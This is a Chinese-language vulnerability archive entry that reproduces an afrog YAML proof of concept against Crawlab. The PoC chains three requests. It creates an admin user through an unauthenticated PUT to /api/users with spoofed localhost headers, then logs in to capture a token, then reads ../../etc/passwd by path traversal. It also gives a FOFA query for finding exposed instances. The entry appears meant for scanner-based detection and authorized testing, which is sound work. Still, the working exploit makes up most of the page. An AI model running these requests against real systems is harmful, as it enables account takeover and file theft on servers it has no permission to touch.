---
title: 'crawlab-any-adduser-and-anyfile-read: Crawlab users 任意用户添加漏洞 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: CrawLab
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/crawlab-any-adduser-and-anyfile-read.yaml
biupoc_url: https://poc.biu.life/ti/ObEN-umFUe2xkLD-hIJwXU7o9m1C2D_oQ7qvH2kL2dvx6S-rDXzcC3odi6BrTZ3AeW0owqiqQ-49-yCn8Tcp5Mx3bBA1_PfVTbWJkVVzU5H52GXsb2Sm6VapMyElMCvRWNt22wFj3BclMUQKWw
references:
- https://www.saury.net/2214.html
- https://github.com/emadshanab/goby-poc/blob/main/Crawlab-Arbitrary-File-Read.json
- https://github.com/crawlab-team/crawlab
---

# crawlab-any-adduser-and-anyfile-read: Crawlab users 任意用户添加漏洞 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ObEN-umFUe2xkLD-hIJwXU7o9m1C2D_oQ7qvH2kL2dvx6S-rDXzcC3odi6BrTZ3AeW0owqiqQ-49-yCn8Tcp5Mx3bBA1_PfVTbWJkVVzU5H52GXsb2Sm6VapMyElMCvRWNt22wFj3BclMUQKWw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CrawLab
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Crawlab users 的 api 存在任意用户添加，且添加为未授权接口，可通过添加后在后台进一步攻击。漏洞影响:Crawlab v0.0.1fofa: title="Crawlab"

## PoC

```yaml
id: crawlab-any-adduser-and-anyfile-read

info:
  name: Crawlab users 任意用户添加漏洞 任意文件读取漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    Crawlab users 的 api 存在任意用户添加，且添加为未授权接口，可通过添加后在后台进一步攻击。漏洞影响:Crawlab v0.0.1
    fofa: title="Crawlab"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Crawlab%20users%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E6%B7%BB%E5%8A%A0%E6%BC%8F%E6%B4%9E.md
  tags: crawlab,anyadduser,anyfileread
  created: 2024/04/04

set:
  r1: randomLowercase(20)
rules:
  r0:
    request:
      method: PUT
      path: /api/users
      headers:
        Accept: application/json, text/plain, */*
        x-forwarded-for: 127.0.0.1
        x-originating-ip: 127.0.0.1
        x-remote-ip: 127.0.0.1
        x-remote-addr: 127.0.0.1
      body: |
        {"username":"{{r1}}","password":"{{r1}}","role":"admin","email":"{{r1}}@qq.com"}
    expression: response.status == 200 && response.body.bcontains(b'"status":') && response.body.bcontains(b'"ok') && response.body.bcontains(b'"message":') && response.body.bcontains(b'"success"')
  r1:
    request:
      method: POST
      path: /api/login
      headers:
        Accept: application/json, text/plain, */*
        Content-Type: application/json;charset=UTF-8
        x-forwarded-for: 127.0.0.1
        x-originating-ip: 127.0.0.1
        x-remote-ip: 127.0.0.1
        x-remote-addr: 127.0.0.1
      body: |
        {"username":"{{r1}}","password":"{{r1}}"}
    expression: response.status == 200 && response.body.bcontains(b'"status":') && response.body.bcontains(b'"ok') && response.body.bcontains(b'"message":') && response.body.bcontains(b'"success"')
    output:
      search: '"\"data\":\"(?P<authdata>.+?)\",".bsubmatch(response.body)'
      authdata: search["authdata"]
  r2:
    request:
      method: GET
      path: /api/file?path=../../etc/passwd
      headers:
        Accept: application/json, text/plain, */*
        Authorization: "{{authdata}}"
        x-forwarded-for: 127.0.0.1
        x-originating-ip: 127.0.0.1
        x-remote-ip: 127.0.0.1
        x-remote-addr: 127.0.0.1
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() && r1() && r2()
```

独立文件：[`pocs/2025/2025_crawlab-any-adduser-and-anyfile-read-crawlab-users-任意用户添加漏洞-任意文件读取漏洞.yaml`](../../pocs/2025/2025_crawlab-any-adduser-and-anyfile-read-crawlab-users-任意用户添加漏洞-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/crawlab-any-adduser-and-anyfile-read.yaml
- https://www.saury.net/2214.html
- https://github.com/emadshanab/goby-poc/blob/main/Crawlab-Arbitrary-File-Read.json
- https://github.com/crawlab-team/crawlab
